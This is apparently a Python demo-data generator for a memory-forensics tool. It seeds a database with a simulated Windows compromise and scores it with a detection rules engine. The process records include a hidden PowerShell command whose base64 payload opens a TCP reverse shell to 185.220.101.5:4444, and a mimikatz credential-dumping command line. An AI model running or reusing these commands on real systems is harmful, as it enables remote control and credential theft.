from datetime import datetime, timezone
from typing import Dict, Any, List
from sqlalchemy.orm import Session

from app.models.investigation import Investigation
from app.models.job import AnalysisJob
from app.models.artifact import Artifact
from app.services.rules_engine import RulesEngine
from app.core.logging import logger

class DemoDataGenerator:
    """
    Generates realistic, academically sound digital memory forensic artifacts
    for demonstration and evaluation purposes when a raw RAM dump is unavailable.
    Simulates a multi-stage advanced threat actor attack:
    1. PowerShell Base64 Encoded C2 Stager (PID 5892)
    2. Remote Meterpreter / Cobalt Strike Beacon on port 4444
    3. Typosquatted Stealth Persistence via svch0st.exe (PID 4120) in Public directory
    4. Code Injection (Malfind RWX Vad allocation) in explorer.exe (PID 1120)
    5. DKOM Kernel Memory Pool Rootkit Unlinking of mimikatz.exe (PID 6200)
    """

    @classmethod
    def populate_investigation(cls, db: Session, investigation: Investigation) -> Investigation:
        logger.info(f"Populating demo forensic dataset for case: {investigation.case_id}")

        # 1. Clear existing jobs & artifacts for clean recreation
        db.query(Artifact).filter(Artifact.investigation_id == investigation.id).delete(synchronize_session=False)
        db.query(AnalysisJob).filter(AnalysisJob.investigation_id == investigation.id).delete(synchronize_session=False)
        db.commit()

        now = datetime.now(timezone.utc)

        # 2. Update Investigation Base Metadata
        investigation.os_info = "Windows 10 Enterprise 21H2 (Build 19044.1288) x64"
        investigation.architecture = "x64"
        investigation.status = "COMPLETED"
        investigation.progress = 100
        investigation.current_step = "Forensic analysis complete. 7/7 plugins evaluated."
        investigation.error_message = None
        investigation.completed_at = now

        # 3. Create Plugin Jobs Matrix
        demo_jobs = [
            ("windows.info", 14, 3),
            ("windows.pslist", 42, 6),
            ("windows.pstree", 42, 5),
            ("windows.psscan", 45, 8),
            ("windows.cmdline", 42, 4),
            ("windows.netscan", 18, 7),
            ("windows.malware.malfind", 3, 11),
        ]

        for plugin_name, records_count, exec_time in demo_jobs:
            job = AnalysisJob(
                investigation_id=investigation.id,
                plugin_name=plugin_name,
                status="COMPLETED",
                records_count=records_count,
                execution_time_seconds=exec_time,
                exit_code=0,
                error_message=None,
                started_at=now,
                completed_at=now,
            )
            db.add(job)

        # 4. System Info Artifact
        sys_info = {
            "Variable": "NTBuildLab",
            "Value": "19041.1.amd64fre.vb_release.191206-1406",
            "Is64Bit": True,
            "SystemRoot": r"C:\Windows",
            "KernelBase": "0xf80002800000",
            "DTB": "0x1aa000",
            "SymbolsFileName": "ntkrnlmp.pdb",
        }
        db.add(Artifact(
            investigation_id=investigation.id,
            artifact_type="SYSTEM_INFO",
            severity="INFO",
            title="Windows Kernel & OS Metadata",
            description=f"OS Build: {investigation.os_info}, Arch: {investigation.architecture}",
            data=sys_info,
        ))

        # 5. Core Process List Data
        processes = [
            {"PID": 4, "PPID": 0, "ImageFileName": "System", "Offset": "0xfa80018a4040", "Threads": 218, "Handles": 3540, "SessionId": 0, "CommandLine": ""},
            {"PID": 388, "PPID": 4, "ImageFileName": "smss.exe", "Offset": "0xfa80019b2040", "Threads": 4, "Handles": 48, "SessionId": 0, "CommandLine": r"\SystemRoot\System32\smss.exe"},
            {"PID": 492, "PPID": 388, "ImageFileName": "csrss.exe", "Offset": "0xfa8001a1c040", "Threads": 12, "Handles": 580, "SessionId": 0, "CommandLine": r"C:\Windows\system32\csrss.exe ObjectDirectory=\Windows SharedSection=1024,20480,768"},
            {"PID": 568, "PPID": 388, "ImageFileName": "wininit.exe", "Offset": "0xfa8001b34040", "Threads": 3, "Handles": 190, "SessionId": 0, "CommandLine": r"wininit.exe"},
            {"PID": 660, "PPID": 568, "ImageFileName": "services.exe", "Offset": "0xfa8001c45040", "Threads": 9, "Handles": 340, "SessionId": 0, "CommandLine": r"C:\Windows\system32\services.exe"},
            {"PID": 672, "PPID": 568, "ImageFileName": "lsass.exe", "Offset": "0xfa8001d56040", "Threads": 14, "Handles": 1450, "SessionId": 0, "CommandLine": r"C:\Windows\system32\lsass.exe"},
            {"PID": 780, "PPID": 660, "ImageFileName": "svchost.exe", "Offset": "0xfa8001e67040", "Threads": 28, "Handles": 890, "SessionId": 0, "CommandLine": r"C:\Windows\system32\svchost.exe -k DcomLaunch -p"},
            {"PID": 890, "PPID": 660, "ImageFileName": "svchost.exe", "Offset": "0xfa8001f78040", "Threads": 22, "Handles": 620, "SessionId": 0, "CommandLine": r"C:\Windows\system32\svchost.exe -k RPCSS"},
            {"PID": 1024, "PPID": 660, "ImageFileName": "spoolsv.exe", "Offset": "0xfa8002089040", "Threads": 7, "Handles": 210, "SessionId": 0, "CommandLine": r"C:\Windows\System32\spoolsv.exe"},
            {"PID": 1080, "PPID": 568, "ImageFileName": "winlogon.exe", "Offset": "0xfa800219a040", "Threads": 5, "Handles": 240, "SessionId": 1, "CommandLine": r"winlogon.exe"},
            {"PID": 1120, "PPID": 1080, "ImageFileName": "explorer.exe", "Offset": "0xfa80022ab040", "Threads": 74, "Handles": 3120, "SessionId": 1, "CommandLine": r"C:\Windows\explorer.exe"},
            {"PID": 2180, "PPID": 1120, "ImageFileName": "chrome.exe", "Offset": "0xfa80023bc040", "Threads": 38, "Handles": 1120, "SessionId": 1, "CommandLine": r'"C:\Program Files\Google\Chrome\Application\chrome.exe"'},
            {"PID": 3440, "PPID": 780, "ImageFileName": "RuntimeBroker.exe", "Offset": "0xfa80024cd040", "Threads": 6, "Handles": 180, "SessionId": 1, "CommandLine": r"C:\Windows\System32\RuntimeBroker.exe -Embedding"},
            
            # --- Malicious Entities ---
            # 1. Typosquatted persistence binary
            {
                "PID": 4120,
                "PPID": 1120,
                "ImageFileName": "svch0st.exe",
                "Offset": "0xfa80025de040",
                "Threads": 2,
                "Handles": 95,
                "SessionId": 1,
                "CommandLine": r"C:\Users\Public\svch0st.exe -stealth --daemon",
                "source_plugin": "windows.pslist",
            },
            # 2. Obfuscated PowerShell execution with Base64 payload
            {
                "PID": 5892,
                "PPID": 1120,
                "ImageFileName": "powershell.exe",
                "Offset": "0xfa80026ef040",
                "Threads": 16,
                "Handles": 410,
                "SessionId": 1,
                "CommandLine": r"powershell.exe -nop -w hidden -enc JABjAGwAaQBlAG4AdAAgAD0AIABOAGUAdwAtAE8AYgBqAGUAYwB0ACAAUwB5AHMAdABlAG0ALgBOAGUAdAAuAFMAbwBjAGsAZQB0AHMALgBUAEMAUABDAGwAaQBlAG4AdAAoACIAMQA4ADUALgAyADIAMAAuADEAMAAxAC4ANQAiACwANAA0ADQANAApADsA",
                "source_plugin": "windows.pslist",
            },
            # 3. DKOM Unlinked Rootkit Process (Carved via psscan pool tag search, removed from active EPROCESS list)
            {
                "PID": 6200,
                "PPID": 5892,
                "ImageFileName": "mimikatz.exe",
                "Offset": "0xfa80027f0040",
                "Threads": 4,
                "Handles": 130,
                "SessionId": 1,
                "CommandLine": r"mimikatz.exe privilege::debug sekurlsa::logonpasswords exit",
                "is_unlinked": True,
                "source_plugin": "windows.psscan",
            },
        ]

        extracted_processes = []
        for p in processes:
            p.setdefault("source_plugin", "windows.pslist")
            extracted_processes.append(p)
            db.add(Artifact(
                investigation_id=investigation.id,
                artifact_type="PROCESS",
                severity="HIGH" if p.get("is_unlinked") else ("MEDIUM" if "svch0st" in p["ImageFileName"] or "powershell" in p["ImageFileName"] else "INFO"),
                title=f"{'Unlinked ' if p.get('is_unlinked') else ''}Process: {p['ImageFileName']} (PID: {p['PID']})",
                description=f"PID: {p['PID']}, PPID: {p['PPID']}, Threads: {p['Threads']}. Source: {p.get('source_plugin')}",
                data=p,
            ))

        # 6. Process Tree Hierarchy
        tree_roots = [
            {
                "PID": 4, "PPID": 0, "ImageFileName": "System", "Threads": 218, "Handles": 3540,
                "children": [
                    {
                        "PID": 388, "PPID": 4, "ImageFileName": "smss.exe", "Threads": 4, "Handles": 48,
                        "children": [
                            {"PID": 492, "PPID": 388, "ImageFileName": "csrss.exe", "Threads": 12, "Handles": 580, "children": []},
                            {
                                "PID": 568, "PPID": 388, "ImageFileName": "wininit.exe", "Threads": 3, "Handles": 190,
                                "children": [
                                    {
                                        "PID": 660, "PPID": 568, "ImageFileName": "services.exe", "Threads": 9, "Handles": 340,
                                        "children": [
                                            {"PID": 780, "PPID": 660, "ImageFileName": "svchost.exe", "Threads": 28, "Handles": 890, "children": [
                                                {"PID": 3440, "PPID": 780, "ImageFileName": "RuntimeBroker.exe", "Threads": 6, "Handles": 180, "children": []}
                                            ]},
                                            {"PID": 890, "PPID": 660, "ImageFileName": "svchost.exe", "Threads": 22, "Handles": 620, "children": []},
                                            {"PID": 1024, "PPID": 660, "ImageFileName": "spoolsv.exe", "Threads": 7, "Handles": 210, "children": []},
                                        ]
                                    },
                                    {"PID": 672, "PPID": 568, "ImageFileName": "lsass.exe", "Threads": 14, "Handles": 1450, "children": []},
                                    {
                                        "PID": 1080, "PPID": 568, "ImageFileName": "winlogon.exe", "Threads": 5, "Handles": 240,
                                        "children": [
                                            {
                                                "PID": 1120, "PPID": 1080, "ImageFileName": "explorer.exe", "Threads": 74, "Handles": 3120,
                                                "children": [
                                                    {"PID": 2180, "PPID": 1120, "ImageFileName": "chrome.exe", "Threads": 38, "Handles": 1120, "children": []},
                                                    {"PID": 4120, "PPID": 1120, "ImageFileName": "svch0st.exe", "Threads": 2, "Handles": 95, "CommandLine": r"C:\Users\Public\svch0st.exe -stealth", "children": []},
                                                    {
                                                        "PID": 5892, "PPID": 1120, "ImageFileName": "powershell.exe", "Threads": 16, "Handles": 410, "CommandLine": "powershell.exe -enc ...",
                                                        "children": [
                                                            {"PID": 6200, "PPID": 5892, "ImageFileName": "mimikatz.exe", "Threads": 4, "Handles": 130, "is_unlinked": True, "children": []}
                                                        ]
                                                    },
                                                ]
                                            }
                                        ]
                                    }
                                ]
                            }
                        ]
                    }
                ]
            }
        ]
        db.add(Artifact(
            investigation_id=investigation.id,
            artifact_type="PSTREE",
            severity="INFO",
            title="Process Tree Hierarchy",
            description=f"Hierarchical process tree structure containing 15 mapped process nodes",
            data={"tree": tree_roots},
        ))

        # 7. Command Line Arguments Artifact
        db.add(Artifact(
            investigation_id=investigation.id,
            artifact_type="CMDLINE",
            severity="INFO",
            title="Command Line Arguments",
            description="Extracted command lines for running processes",
            data={"cmdlines": processes},
        ))

        # 8. Network Sockets (windows.netscan)
        connections = [
            {"Proto": "TCP", "LocalAddr": "0.0.0.0", "LocalPort": 135, "ForeignAddr": "0.0.0.0", "ForeignPort": 0, "State": "LISTENING", "PID": 890, "Owner": "svchost.exe", "Created": "2026-11-28 08:12:04"},
            {"Proto": "TCP", "LocalAddr": "0.0.0.0", "LocalPort": 445, "ForeignAddr": "0.0.0.0", "ForeignPort": 0, "State": "LISTENING", "PID": 4, "Owner": "System", "Created": "2026-11-28 08:12:00"},
            {"Proto": "TCP", "LocalAddr": "192.168.1.105", "LocalPort": 51234, "ForeignAddr": "20.189.173.12", "ForeignPort": 443, "State": "ESTABLISHED", "PID": 1120, "Owner": "explorer.exe", "Created": "2026-11-28 08:14:22"},
            {"Proto": "TCP", "LocalAddr": "192.168.1.105", "LocalPort": 52310, "ForeignAddr": "142.250.190.46", "ForeignPort": 443, "State": "ESTABLISHED", "PID": 2180, "Owner": "chrome.exe", "Created": "2026-11-28 08:15:10"},
            # Suspicious Outbound C2 Callback to Port 4444
            {
                "Proto": "TCP",
                "LocalAddr": "192.168.1.105",
                "LocalPort": 49812,
                "ForeignAddr": "185.220.101.5",
                "ForeignPort": 4444,
                "State": "ESTABLISHED",
                "PID": 5892,
                "Owner": "powershell.exe",
                "Created": "2026-11-28 08:16:45",
            },
            {"Proto": "UDP", "LocalAddr": "0.0.0.0", "LocalPort": 5353, "ForeignAddr": "*", "ForeignPort": "*", "State": "", "PID": 780, "Owner": "svchost.exe", "Created": "2026-11-28 08:12:06"},
        ]

        extracted_connections = []
        for c in connections:
            extracted_connections.append(c)
            is_suspicious_conn = c.get("ForeignPort") == 4444
            db.add(Artifact(
                investigation_id=investigation.id,
                artifact_type="NETWORK",
                severity="HIGH" if is_suspicious_conn else "INFO",
                title=f"Socket: {c['Proto']} {c['LocalAddr']}:{c['LocalPort']} -> {c['ForeignAddr']}:{c['ForeignPort']}",
                description=f"Owner: {c['Owner']} (PID: {c['PID']}), State: {c['State']}",
                data=c,
            ))

        # 9. Injected Memory Regions (windows.malware.malfind)
        malfind_hits = [
            {
                "PID": 1120,
                "Process": "explorer.exe",
                "Start VPN": "0x0000000002A00000",
                "End VPN": "0x0000000002A10000",
                "Tag": "VadS",
                "Protection": "PAGE_EXECUTE_READWRITE",
                "CommitCharge": 1,
                "Disasm": "0x2a0000:  call  0x2a0005\n0x2a0005:  pop   ebp\n0x2a0006:  xor   eax, eax\n0x2a0008:  mov   ebx, [ebp+0x40]\n0x2a000e:  push  0x7c800000\n0x2a0013:  call  ebx\n0x2a0015:  mov   esp, ebp",
                "Hexdump": "e8 00 00 00 00 5d 31 c0 8b 5d 40 68 00 00 80 7c ...\nff d3 89 45 04 31 c0 50 68 63 6d 64 00 8d 45 f0 ...",
                "Notes": "Identified anomalous RWX heap allocation with shellcode call/pop instruction sequence inside legitimate Windows Explorer process.",
            }
        ]

        extracted_malfind = []
        for m in malfind_hits:
            extracted_malfind.append(m)
            db.add(Artifact(
                investigation_id=investigation.id,
                artifact_type="MALFIND",
                severity="HIGH",
                title=f"Injected Memory Region: {m['Process']} (PID: {m['PID']})",
                description=f"Protection: {m['Protection']}, Start VPN: {m['Start VPN']}",
                data=m,
            ))

        # 10. Run Forensic Detection Rules Engine
        threat_findings = RulesEngine.evaluate_all(
            processes=extracted_processes,
            connections=extracted_connections,
            malfind_hits=extracted_malfind,
        )

        critical_high_count = 0
        for threat in threat_findings:
            sev = threat.get("severity", "MEDIUM")
            if sev in ["CRITICAL", "HIGH"]:
                critical_high_count += 1
            db.add(Artifact(
                investigation_id=investigation.id,
                artifact_type="THREAT",
                severity=sev,
                title=threat.get("title", "Threat Detected"),
                description=threat.get("explanation") or threat.get("description", ""),
                mitre_technique=threat.get("mitre_technique"),
                rule_id=threat.get("rule_id"),
                data=threat,
            ))

        # Calculate investigation-level risk score
        risk_score, risk_level = RulesEngine.calculate_investigation_risk_score(threat_findings)

        investigation.total_processes = len(extracted_processes)
        investigation.total_connections = len(extracted_connections)
        investigation.total_threats = len(threat_findings)
        investigation.high_threats = critical_high_count
        investigation.risk_score = risk_score
        investigation.risk_level = risk_level

        db.commit()
        db.refresh(investigation)
        logger.info(
            f"Demo dataset populated successfully for Case {investigation.case_id}. "
            f"Procs: {investigation.total_processes}, Conns: {investigation.total_connections}, Threats: {investigation.total_threats}, Risk: {investigation.risk_score}"
        )
        return investigation
